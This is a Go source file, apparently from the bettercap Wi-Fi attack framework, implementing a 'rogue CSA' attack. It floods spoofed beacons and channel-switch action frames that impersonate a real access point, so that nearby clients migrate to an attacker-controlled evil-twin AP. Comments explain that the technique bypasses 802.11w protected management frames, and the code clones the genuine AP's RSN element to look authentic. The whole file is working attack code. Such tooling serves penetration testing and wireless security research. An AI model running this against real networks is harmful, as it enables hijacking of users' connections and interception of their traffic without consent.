//go:build linux

package wifi

import (
	"fmt"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/network"
	"github.com/bettercap/bettercap/v2/packets"

	"github.com/gopacket/gopacket/layers"
)

// rogueCSA sends a flood of beacons spoofing the given access point and
// carrying a channel switch announcement to the rogue's channel: clients
// following the CSA land on our impersonation. Unlike deauthentication this
// also works on 802.11w (PMF) protected links, because beacons are broadcast
// and never protected. The shadow is briefly moved to the AP's channel for
// the announcement and then moved back.
func (mod *WiFiModule) rogueCSA(apMac string) error {
	if !mod.rogue.running.Load() || mod.rogue.ap == nil || mod.rawTransport == nil {
		return errNotRunning
	}
	if !mod.ibssShadow {
		return fmt.Errorf("the IBSS shadow is not available, can not change channels")
	}

	var ap *network.AccessPoint
	for _, candidate := range mod.Session.WiFi.List() {
		if candidate.BSSID() == network.NormalizeMac(apMac) {
			ap = candidate
			break
		}
	}
	if ap == nil {
		return fmt.Errorf("%s is an unknown BSSID (run wifi.recon first)", apMac)
	}

	apChannel := network.Dot11Freq2Chan(ap.Snapshot().Frequency)
	ourChannel := mod.rogue.ap.Channel()
	if apChannel == ourChannel {
		return fmt.Errorf("the rogue AP is already on channel %d", apChannel)
	}

	apBSSID, err := net.ParseMAC(ap.BSSID())
	if err != nil {
		return err
	}

	mod.Info("announcing %s moving to channel %d ...", apMac, ourChannel)

	csa := packets.Dot11Info(layers.Dot11InformationElementIDSwitchChannelAnnounce, []byte{0, byte(ourChannel), 1})
	// advertise the AP's exact cloned RSN IE: the generic one would get
	// re-learned by our own beacon handler and poison the clone (and looks
	// nothing like the real AP to clients)
	customRSN := mod.rogue.ap.ClonedRSNIE(ap.ESSID())
	// one move per direction: IBSS joins are slow (~300ms of phy churn each),
	// so the old multi-round pattern spent more time mid-join than flooding.
	// A single continuous flood covers several DTIMs of sleeping clients; the
	// inner gate cuts it the moment anyone starts (re)authenticating with us.
	// When the caller already placed the shadow on the AP's channel (the
	// autosteer loop owns the position then), flood in place and leave the
	// phy there: what the caller sends next (deauth) must ride this channel.
	alreadyThere := mod.ibssShadowChannel == apChannel
	if !alreadyThere {
		if err := mod.joinIBSSShadow(apChannel, nil); err != nil {
			return fmt.Errorf("could not move to channel %d: %v", apChannel, err)
		}
	}
	for i := uint16(0); i < 150 && mod.rogue.running.Load(); i++ {
		// a client engaging us mid-burst needs us home NOW: the joins are
		// slow, and every extra 10 ms away can eat its handshake frames
		if mod.rogue.ap.AnyClientEngaging(10 * time.Second) {
			break
		}
		if err, pkt := packets.NewDot11Beacon(packets.Dot11ApConfig{
			SSID:               ap.ESSID(),
			BSSID:              apBSSID,
			Channel:            apChannel,
			Encryption:         !ap.IsOpen(),
			CustomRSN:          customRSN,
			SpectrumManagement: true,
		}, i, csa); err == nil {
			mod.rawTransport.SendBestEffort(pkt)
		}
		// the action frame variant: clients that ignore CSA IEs in beacons
		// (Android, unless the AP advertised spectrum management) often still
		// honor the spectrum-management action frame
		if err, pkt := packets.NewDot11CSAAction(network.BroadcastHw, apBSSID, ourChannel, i); err == nil {
			mod.rawTransport.SendBestEffort(pkt)
		}
		time.Sleep(10 * time.Millisecond)
	}
	if !alreadyThere {
		if err := mod.joinIBSSShadow(ourChannel, nil); err != nil {
			mod.Warning("could not move back to channel %d: %v", ourChannel, err)
		}
	}
	if mod.rogue.ap.AnyClientEngaging(10 * time.Second) {
		mod.Debug("a client is engaging us, stopped the CSA flood")
	}
	return nil
}
